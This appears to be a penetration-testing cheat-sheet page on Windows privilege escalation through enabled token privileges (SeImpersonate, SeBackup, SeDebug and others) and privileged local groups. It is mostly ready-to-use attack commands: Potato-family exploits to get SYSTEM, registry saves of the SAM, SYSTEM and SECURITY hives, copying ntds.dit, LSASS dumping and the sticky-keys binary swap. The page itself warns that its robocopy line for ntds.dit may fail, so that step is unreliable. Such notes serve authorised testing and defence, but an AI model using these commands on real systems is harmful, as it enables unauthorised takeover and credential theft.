---
title: Token privileges
description: Abuse enabled token privileges and privileged local groups — fast SYSTEM if present.
status: needs-review
origin: privilege-escalation/windows-privesc.md §3, §12
related:
  - windows-privilege-escalation/enumeration
  - post-exploitation/credential-looting
---

`whoami /priv` — look for these **Enabled**:

- **SeImpersonatePrivilege / SeAssignPrimaryToken** → Potato family:
```cmd
C:\> PrintSpoofer.exe -i -c cmd                 # Win10/2019 (spooler)
C:\> GodPotato -cmd "cmd /c whoami"             # broad 2012R2–2022
C:\> JuicyPotatoNG.exe -t * -p cmd.exe
C:\> SweetPotato.exe -p cmd.exe
```
- **SeBackupPrivilege / SeRestorePrivilege** → read any file / grab hives:
```powershell
reg save HKLM\SAM sam.hiv; reg save HKLM\SYSTEM sys.hiv
robocopy /b C:\Windows\NTDS . ntds.dit          # on a DC
# then secretsdump offline (see AD / post-ex)
```

> [!WARNING]
> **Needs review:** on a running domain controller `ntds.dit` is held open by Active
> Directory, so a direct `robocopy /b` of the live file typically fails with
> a sharing violation. The usual approach copies it from a Volume Shadow
> Copy instead. Verify before relying on this line.

- **SeDebugPrivilege** → dump LSASS / migrate into SYSTEM process.
- **SeTakeOwnership** → take a privileged binary/file, replace it.
- **SeLoadDriver**, **SeManageVolume**, **SeTcb** — each has a documented path.

## Every exploitable token privilege (`whoami /priv`)

| Privilege | Abuse |
|-----------|-------|
| SeImpersonatePrivilege | Potato family (PrintSpoofer/GodPotato/JuicyPotatoNG) → SYSTEM |
| SeAssignPrimaryTokenPrivilege | same as above |
| SeDebugPrivilege | dump/inject LSASS, migrate to SYSTEM process |
| SeBackupPrivilege | read any file; copy SAM/SYSTEM/NTDS |
| SeRestorePrivilege | write any file; overwrite a service binary, or UtilMan/sethc |
| SeTakeOwnershipPrivilege | take ownership of a privileged file/key, then replace |
| SeLoadDriverPrivilege | load a vulnerable signed driver (BYOVD) |
| SeManageVolumePrivilege | gain write to C:\ root → DLL plant |
| SeTcbPrivilege / SeCreateTokenPrivilege | forge a SYSTEM token |

```cmd
:: SeRestore/SeBackup "sticky keys as SYSTEM" style replace (needs the privilege):
:: take sethc.exe / Utilman.exe and swap with cmd.exe, trigger at logon screen.
:: SeBackup grab of the hives:
reg save HKLM\SAM sam & reg save HKLM\SYSTEM system & reg save HKLM\SECURITY security
```

## More Potato / SYSTEM

```cmd
GodPotato -cmd "cmd /c whoami"       :: broad 2012R2–2022
DeadPotato / EfsPotato / SharpEfsPotato
PrintSpoofer64.exe -i -c cmd         :: spooler on Win10/2019
```

## Privileged local groups

```text
Backup Operators  -> SeBackup/SeRestore -> grab SAM/SYSTEM/NTDS offline
Server Operators  -> reconfigure a service to run your payload as SYSTEM
DnsAdmins         -> load a malicious DLL via dnscmd (needs DNS server)
Hyper-V Admins / Print Operators / Event Log Readers -> known escalation paths
```
